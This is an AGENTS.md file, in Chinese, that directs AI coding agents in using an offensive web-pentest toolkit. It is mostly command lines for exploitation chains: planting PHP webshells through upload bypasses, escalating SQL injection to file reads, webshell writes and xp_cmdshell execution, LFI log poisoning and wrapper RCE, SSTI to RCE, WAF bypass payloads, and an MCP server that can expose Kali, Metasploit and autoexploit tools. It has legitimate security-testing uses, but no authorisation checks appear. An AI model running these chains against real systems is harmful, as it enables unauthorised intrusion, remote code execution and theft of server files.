# AGENTS.md — aimy-skill 跨智能体接入指南

> 本文件是给所有 AI 智能体（Claude Code / Cursor / Cline / Aider / OpenCode 等）的通用入口。
> aimy-skill 是**验证判定层**：人工/爬虫发现可疑点后，由它快速确认、取证据、出报告，不做全站盲扫。

## 运行方式（任意 agent 通用）

```bash
python main.py <command> [args]      # 命令结果输出结构化 JSON（含 _meta；JSONL 每行均有）
python main.py --json doctor         # 装后自检：依赖/Kali/浏览器/OOB/目录权限
python main.py list                  # 列出全部 101 条命令
python main.py --json manifest       # 命令契约（与 data/tools.json 同 schema）
python -m tools.export_manifest      # 从运行时解析器再生成 data/tools.json
python -m aimy_mcp.server            # MCP 接入（100 个可执行顶层命令 + 11 个默认暴露的 kali 子命令 = 111 工具；默认排除 kali-exec / kali-msfconsole / kali-autoexploit 这 3 个本地执行工具，设 AIMY_MCP_ALLOW_LOCAL_EXEC=1 可显式放行至 114 个，见 aimy_mcp/server.py）
```

## 六步工作流

1. **信息收集** `python main.py recon TARGET --deep` / `waf TARGET` / `portscan` / `dirfuzz`
2. **攻击面** `crawl` / `param-mine` / `graphql`
3. **登录保活** `login --auth-url URL --auth-type form --auth-user U --auth-pass P` → 返回 `session_id`；会话默认写入已忽略的 `data/sessions/`
4. **定向检测** 按下方路由表选命令，追加 `--session-id <id>` 保持登录态
5. **验证穿透** 工具自带负对照/误报过滤，报告前人工复测一次
6. **报告** 要素 = 接口 + 参数 + payload + 响应差异 + 影响面 + 复现步骤

## 路由表（可疑点 → 命令 → 技能文件）

| 可疑点 | 命令 | 技能文件 `ai-mian/hack-skills/skills/` |
|---|---|---|
| 数字 id 参数 | `sqlcheck` / `sqli-weaponize` | `sqli-sql-injection/SKILL.md` |
| 注入点不在 query（cookie / header / JSON / path） | `pointscan` | 对应注入类 SKILL.md（先定载体再选 payload） |
| 输出/回显点 | `xsscheck` / `xss-validate` | `xss-cross-site-scripting/SKILL.md` |
| 留言/评论/资料等写入点 | `xss-store` | `xss-cross-site-scripting/SKILL.md`（存储型） |
| 邮件模板/报表名/昵称等模板字段 | `ssti-store` | `ssti-server-side-template-injection/SKILL.md`（存储型） |
| 找到 swagger / api-docs | `api-surface` | `api-authorization-and-bola/SKILL.md` |
| 有上传表单 / 上传接口 | `upload-shell` | `upload-insecure-files/SKILL.md`（利用，不只是检测） |
| 已确认 SQLi，想拿文件或命令 | `sqli-rce` | `sqli-sql-injection/SKILL.md` + `reverse-shell-techniques/SKILL.md` |
| 已确认 LFI，想读文件或验证 RCE | `lfi-rce` | `path-traversal-lfi/SKILL.md` + `reverse-shell-techniques/SKILL.md` |
| ping 等命令执行点 | `cmdi` | `cmdi-command-injection/SKILL.md` |
| 模板渲染点 | `ssti` | `ssti-server-side-template-injection/SKILL.md` |
| 已确认 SSTI，想识别引擎并验证 RCE | `ssti-rce` | `ssti-server-side-template-injection/SKILL.md` |
| 文件下载/路径参数 | `lfi` | `path-traversal-lfi/SKILL.md` |
| 请求 URL 参数外联 | `ssrf` / `ssrf-pwn` | `ssrf-server-side-request-forgery/SKILL.md` |
| 双账号越权对比 | `idor` | `idor-broken-object-authorization/SKILL.md` |
| JWT/Token | `jwt` / `jwt-exploit` | `jwt-oauth-token-attacks/SKILL.md` |
| 有 WAF 拦截 | `waf` / `waf-heavy` / `poja` | `waf-bypass-techniques/SKILL.md` + `aimy-armor-break/SKILL.md` |
| 请求走私 | `smuggler` | `request-smuggling/SKILL.md` |
| 云凭据泄露 | `cloud-pwn` | `cloud_pwn` 模块 |

## 破甲（防御绕过）一键

```bash
python main.py poja URL --param id --payload "1' OR 1=1 -- -" [--waf cloudflare] [--session-id <id>]
```

## 注入点矩阵（同一条注入链，六个载体）

query 里打不出洞，不代表参数没被拼进 SQL / 模板 / 命令——它可能从 cookie、信任头或 JSON body 进来。

```bash
# 自动枚举 query/cookie(含猜测名)/header/path，逐点跑 sqli/xss/ssti/cmdi/lfi/nosqli
python main.py --json pointscan "http://TARGET/item?id=1" --param id

# 只打某个面（cookie 注入 / XFF 注入 / JSON body）
python main.py --json pointscan "http://TARGET/item?id=1" --param id --points cookie --classes sqli
python main.py --json pointscan "http://TARGET/item?id=1" --param id --points header --classes sqli
python main.py --json pointscan "http://TARGET/api/redeem" --param coupon --points json --classes sqli
```

输出里每条命中都带 `point`（`cookie:uid` / `header:X-Forwarded-For` / `path:2`），
报告时写清"值从哪个载体进来"，这是复现与判定的关键。
预算控制：`--max-points`（默认 40 个注入点）。

## 存储型 XSS（写入 → 二次渲染）

反射型检测器看不到存储型：payload 存进去，渲染发生在另一个请求（甚至另一个用户）上。
`xss-store` 先证明存储链路通（写 marker 再读回），再判渲染是否转义，因此不会把"没存进去"误报成漏洞。

```bash
# 同一端点 POST 写入 / GET 读出（REST 风格）
python main.py --json xss-store "http://TARGET/comment" --param comment

# 写入与渲染分离的站点分别指定
python main.py --json xss-store "http://TARGET/" --param comment \
  --store-url "http://TARGET/api/comment" --fetch-url "http://TARGET/comments"

# 提交 JSON body
python main.py --json xss-store "http://TARGET/api/comment" --param body --json-body
```

结果里 `storage_confirmed=true` 才说明写入生效；`escaped=true` 表示存进去了但渲染转义（安全）。

## 存储型 SSTI（写入 → 模板渲染）

和存储型 XSS 同一副骨架，判定换成算术：写入 `{{A*B}}`（A/B 每次运行时随机四位），
再看二次渲染有没有返回乘积。**随机操作数**是关键——固定用 `7*7` 会被页面里本来就有的 "49" 骗成误报。

```bash
python main.py --json ssti-store "http://TARGET/profile" --param nickname
python main.py --json ssti-store "http://TARGET/" --param name \
  --store-url "http://TARGET/api/profile" --fetch-url "http://TARGET/preview"
```

结果：`vulnerable=true` 时带 `engine`（`jinja2/twig` / `freemarker` / `thymeleaf` / `erb/ejs` /
`velocity` / `smarty`）；`storage_confirmed=true` 但无命中表示存进去了但没求值。

## OpenAPI 面枚举 + 匿名访问判定

`leak-scan` 只回答"有没有 swagger"。`api-surface` 往下走：拉 spec → 枚举每个接口 →
用**不带任何 cookie 的新会话**逐个请求，只把「spec 声明要鉴权、匿名却返回 JSON 数据」记为漏洞。

```bash
# 给站点根或 api-docs 地址都行（会自动试 8 个常见 spec 路径）
python main.py --json api-surface "http://TARGET/"
python main.py --json api-surface "http://TARGET/v3/api-docs" --max-operations 60
```

返回三组：`findings`（声明鉴权却匿名可读，算洞）、`public`（spec 未声明鉴权，属设计公开，不算洞）、
`protected`（401/403，正常）。判定只认 JSON 响应体：HTML 登录页、空对象、302 都不算。
写请求（POST/PUT/PATCH/DELETE）默认不探测，避免在真实目标上产生状态。

## 全站自动铺开（crawl → 每个参数 × 每个载体）

`pointscan` 一次问一个参数；真实目标有几十上百个参数，用 `surface-matrix` 自动铺开：
爬取页面 / 链接 / 表单 → 去重成 `(url, param, method)` → 逐个跑载体矩阵。

```bash
# 先小预算探路：15 个参数点 × 每个 6 个载体 × sqli,xss
python main.py --json surface-matrix "http://TARGET/" --classes sqli,xss --max-endpoints 15 --max-points 6

# 只看面不测（crawl 结果里的 points_found / sources）
python main.py --json crawl "http://TARGET/" --max-pages 20
```

输出：`surface.points_found / points_tested / sources`，每条命中带
`url` / `param` / `point`（载体）三要素。预算 = `max-endpoints × max-points × classes`。

单 URL 多参数时用 `pointscan --all-params`（同载体上的重复命中会自动折叠）：

```bash
python main.py --json pointscan "http://TARGET/item?id=1&page=2" --all-params --points cookie --classes sqli
```

## 从洞到访问（渗透链）

检测命令只回答"有没有洞"；下面几条回答"能不能进"。判定全部用 oracle，不看状态码。

### 上传 → WebShell → 验证执行

```bash
# 给页面地址，自动解析上传表单
python main.py --json upload-shell "http://TARGET/profile"
# 或直接给上传端点与字段名
python main.py --json upload-shell "http://TARGET/upload" --param file --action "http://TARGET/upload"
# 命中后顺手执行一条命令
python main.py --json upload-shell "http://TARGET/upload" --param file --exec-cmd "id"
```

六种绕过逐个试：裸 `.php`、双扩展 `.php.jpg`、`.phtml`、`.php5`、`.pht`、`GIF89a` 魔术字节。
落点从响应里提取（JSON url/path、HTML 链接），只在响应出现过目录名时才猜兜底路径。
最后用 `?c=echo <随机marker>` 回显证明代码真的执行了——payload 里 marker 用字符串拼接，
所以"存住了但没执行"返回原文时不命中，这是本命令与 `file-upload` 的核心区别。

### SQLi → 文件读取 / 写马 / 命令执行

```bash
# 读文件（要求出现 root:x:0:0 之类的文件特征）
python main.py --json sqli-rce "http://TARGET/item?id=1" --param id --mode read --path /etc/passwd

# 写文件（必须能通过 HTTP 取回才算落地）
python main.py --json sqli-rce "http://TARGET/item?id=1" --param id --mode write \
  --write-path /var/www/html/aimy_x.php --fetch-base http://TARGET

# 命令执行（MSSQL）
python main.py --json sqli-rce "http://TARGET/item?id=1" --param id --mode cmd --dbms mssql
```

- `read`：UNION 通道带 `LOAD_FILE` / `pg_read_file` / `OPENROWSET`，判定要有文件特征
- `write`：`INTO OUTFILE` / `DUMPFILE` 成功后必须 HTTP 取回；没有 web 根时只给 0.4 弱证据
- `cmd`：先证 SQL 可延时（`WAITFOR 0s` vs `3s`），再跑 `xp_cmdshell` 用时间差确认

### LFI → 文件读取 / 日志投毒 / wrapper RCE

```bash
# 读取文件（自动探测 traversal 与 php://filter）
python main.py --json lfi-rce "http://TARGET/download?file=a" --param file --mode read --path /etc/passwd

# 验证 RCE；--mode 可选 log/environ/data/pearcmd/expect/rce/auto
python main.py --json lfi-rce "http://TARGET/download?file=a" --param file --mode auto --exec-cmd "id"
```

### SSTI → 引擎识别 / RCE 验证

```bash
# 随机算术确认模板求值，命中后按引擎投递 RCE marker 并执行命令
python main.py --json ssti-rce "http://TARGET/hello?name=a" --param name --exec-cmd "id"
python main.py --json ssti-rce "http://TARGET/hello?name=a" --param name --engine jinja2 --exec-cmd "id"
```

## 技能库

104 个攻击技能在 `ai-mian/hack-skills/skills/*/SKILL.md`，**纯 Markdown，任意 agent 可直接读取**
（frontmatter 的 `name`/`description` 是 Claude 专用字段，其他 agent 忽略即可）。
技能索引：`ai-mian/hack-skills/site/data/skills.json`。

## 全局参数（所有命令通用）

`--timeout SEC` `--delay SEC` `--mode rookie|veteran` `--format json|jsonl`
`--session-id ID`（login 后复用登录态）`--session-file PATH`（文件方式）
`--ssl-verify` `--auth-type form|api|basic` `--auth-url/--auth-user/--auth-pass`

## 文档

- `docs/tool_guide.md` 命令全量参考 · `docs/vuln_playbooks.md` 8 类漏洞打法 · `docs/report_writing.md` 报告写作
